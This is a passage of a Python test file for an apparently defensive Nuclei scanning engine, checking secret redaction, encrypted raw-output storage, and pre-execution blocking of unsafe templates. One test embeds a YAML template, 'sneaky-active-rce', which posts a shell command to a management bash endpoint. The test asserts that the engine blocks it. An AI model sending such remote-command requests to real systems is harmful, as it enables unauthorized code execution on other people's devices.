                for rp, _, fns in os.walk(raw_dir)
                for fn in fns
            ]
            assert any(preserved_files)
            assert all(fn.endswith(".redacted.jsonl") or fn.endswith(".redacted.log") for fn, _ in preserved_files)
            assert all("UltraSecretBearer_999" not in txt for _, txt in preserved_files)
            for br in r_red.batch_results:
                assert br.raw_artifact_paths == {}
                assert br.artifact_classification == "redacted_derivative_only"
                for meta in br.artifact_metadata.values():
                    assert meta["is_redacted"] is True
                    assert meta["is_complete_unredacted_original"] is False
        finally:
            auth_ctx.clear_secrets()
            db.close()
            eng.dispose()


def test_19_corrections_bc_aes_boundary_json_setcookie_redaction_and_pre_exec_active_block():
    from core.nuclei_execution_engine import _sanitize_secret_patterns

    # 1. Verify strengthened redaction for JSON quoted fields, Set-Cookie, Authorization Basic, JWT & query keys
    sample_raw = "\n".join([
        'HTTP/1.1 200 OK',
        'Set-Cookie: sessionid=CookieSecret_111; Path=/; HttpOnly',
        'Authorization: Basic QWRtaW46U3VwZXJTZWNyZXQ=',
        '{"token": "JsonToken_222", "api_key": "JsonApiKey_333", "password": "JsonPass_444"}',
        'GET /cb?access_token=QuerySecret_555 HTTP/1.1',
        'BearerToken eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTYifQ.sigsecret999',
    ])
    red = _sanitize_secret_patterns(sample_raw)
    for leak in ("CookieSecret_111", "QWRtaW46U3VwZXJTZWNyZXQ=", "JsonToken_222", "JsonApiKey_333", "JsonPass_444", "QuerySecret_555", "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9"):
        assert leak not in red

    # 2. Retaining unredacted original raw output WITHOUT AES-256-GCM sink MUST FAIL CLOSED
    with pytest.raises(ExecutionSecurityError, match="unencrypted_raw_output_retention_prohibited"):
        ExecutionBatchPolicy(retain_unredacted_raw=True).validate()

    # 3. EncryptedArtifactSink integration boundary succeeds cleanly without leaving plaintext original raw files
    class _FakeAesGcmSink:
        encryption_algorithm = "AES-256-GCM"

        def __init__(self) -> None:
            self.stored: List[str] = []

        def store_encrypted(self, artifact_name: str, payload: bytes, metadata: Dict[str, Any]) -> Dict[str, Any]:
            assert metadata["is_complete_unredacted_original"] is True
            self.stored.append(artifact_name)
            return {"storage_ref": f"kms-aes256gcm://{artifact_name}"}

    with tempfile.TemporaryDirectory() as tmp:
        db, eng, ver_id, snap, sdir, hl_svc, plan, ctx = _build_active_sequential_setup(tmp)
        try:
            sink = _FakeAesGcmSink()
            r_enc = NucleiExecutionEngine(backend=_MockContainerBackend(), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(retain_unredacted_raw=True, encrypted_artifact_sink=sink),
                db=db,
                verify_live_headless=False,
            )
            assert r_enc.status == ExecutionRunStatus.COMPLETED
            assert len(sink.stored) >= 1
            assert r_enc.artifact_classification == "encrypted_original_raw"
            assert any("kms-aes256gcm://" in v for b in r_enc.batch_results for v in b.raw_artifact_paths.values())

            # 4. Pre-execution safety recheck blocks an active-command template even inside SequentialExecutionPlan!
            active_tpl_yaml = """id: sneaky-active-rce
info:
  name: Sneaky RCE
  severity: critical
  tags: cve,rce
variables:
  cmd: "echo test | rev"
http:
  - raw:
      - |
        POST /mgmt/tm/util/bash HTTP/1.1
        Host: localhost

        {"utilCmdArgs": "-c '{{cmd}}'"}
"""
            rel_s = "http/cves/sneaky-active-rce.yaml"
            raw_b = active_tpl_yaml.encode("utf-8")
            with open(os.path.join(snap, rel_s), "wb") as fh:
                fh.write(raw_b)
            db.add(
                NucleiTemplate(
                    id=str(uuid.uuid4()),
                    repository_version_id=ver_id,
                    template_id="sneaky-active-rce",
                    name="sneaky-active-rce",
                    description="",
                    severity="critical",
                    tags=["cve", "rce"],
                    protocols=["http"],
                    cve_ids=[],
                    cwe_ids=[],
                    relative_path=rel_s,
                    content_hash=_sha256_bytes(raw_b),
                    security_status="eligible",
                    sequential_eligible=True,
                    independent_eligible=True,
                    template_metadata={},
                    policy_details={"policy_version": "v1.2.0", "engine_validation": {"status": VALIDATION_STATUS_VALIDATED}},
                )
            )
            db.commit()

            sel_svc = TemplateSelectionService(session=db)
            rec = sel_svc.query_templates(
                repository_version_id=ver_id,
                scan_mode=ScanMode.INDEPENDENT,
                filters=TemplateFilter(template_ids=["sneaky-active-rce"]),
            ).templates
            ver_info = sel_svc.get_version_info(ver_id)
            ind_ctx = ExecutionContext(
                scan_job_id="ind-active-rce-block",
                scan_mode=ScanMode.INDEPENDENT.value,
                owner_id=ctx.owner_id,
                primary_target=ctx.primary_target,
                authorized_scopes=ctx.authorized_scopes,
                repository_version_id=ver_id,
                session_dir=sdir,
            )
            ind_contract = NucleiExecutionContract.from_independent_selection(
                context=ind_ctx,
                templates=rec,
                target_inputs=[{"input": ctx.primary_target, "input_key": f"origin|{ctx.primary_target}", "url": ctx.primary_target}],
                protocols=["http"],
                input_type="web_origin_list",
                upstream_templates_version=ver_info.upstream_version,
                upstream_templates_commit=ver_info.upstream_commit,
                repository_snapshot_hash=ver_info.snapshot_hash,
                classification_policy_version=str(ver_info.policy_version),
            )
            bad_backend = _MockContainerBackend()
            r_active_block = NucleiExecutionEngine(backend=bad_backend, headless_service=hl_svc).execute(
                ind_contract, db=db, verify_live_headless=False
            )
            assert r_active_block.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert any("operational_policy_active_command_execution" in e for e in r_active_block.errors)
            assert len(bad_backend.calls) == 0

            # 5. Pre-execution safety recheck ALSO catches an active template forced into a SequentialExecutionPlan!
            import copy
            seq_forged = copy.deepcopy(plan)
            # Replace an http group template entry cleanly to mimic an outdated/bypassed plan carrying sneaky-active-rce
            for grp in seq_forged.planned_execution_groups:
                if "http" in grp.protocols and grp.template_ids:
                    old_tid = grp.template_ids[0]
                    grp.template_ids[0] = "sneaky-active-rce"
                    grp.template_paths.pop(old_tid, None)
                    grp.template_hashes.pop(old_tid, None)
                    grp.template_paths["sneaky-active-rce"] = rel_s
                    grp.template_hashes["sneaky-active-rce"] = _sha256_bytes(raw_b)
                    for pt in seq_forged.planned_templates:
                        if pt.template_id == old_tid:
                            pt.template_id = "sneaky-active-rce"
                            pt.relative_path = rel_s
                            pt.content_hash = _sha256_bytes(raw_b)
                    break
            seq_forged.manifest_hash = seq_forged.compute_manifest_hash()
            seq_bad_backend = _MockContainerBackend()
            r_seq_block = NucleiExecutionEngine(backend=seq_bad_backend, headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(seq_forged, ctx),
                db=db,
                verify_live_headless=False,
            )
            assert r_seq_block.status == ExecutionRunStatus.BLOCKED_PRE_EXECUTION
            assert any("operational_policy_active_command_execution" in e for e in r_seq_block.errors)
            assert len(seq_bad_backend.calls) == 0

            # 6. Temp input/output dirs created during failed runs are cleanly deleted & NEVER retain plaintext secrets
            observed_tmp_dirs: List[str] = []

            def _fail_and_track(req: ContainerRunRequest, _n: int) -> ContainerRunResult:
                observed_tmp_dirs.append(req.input_dir)
                observed_tmp_dirs.append(req.output_dir)
                return ContainerRunResult(returncode=2, stdout="", stderr="failed", error_message="boom")

            r_fail_clean = NucleiExecutionEngine(backend=_MockContainerBackend(handler=_fail_and_track), headless_service=hl_svc).execute(
                NucleiExecutionContract.from_sequential_plan(plan, ctx),
                policy=ExecutionBatchPolicy(max_batch_retries=0),
                db=db,
                verify_live_headless=False,
            )
            assert r_fail_clean.status == ExecutionRunStatus.FAILED
            assert r_fail_clean.cleanup_completed is True
            assert len(observed_tmp_dirs) >= 2
            assert all(not os.path.exists(d) for d in observed_tmp_dirs)
        finally:
            db.close()
            eng.dispose()


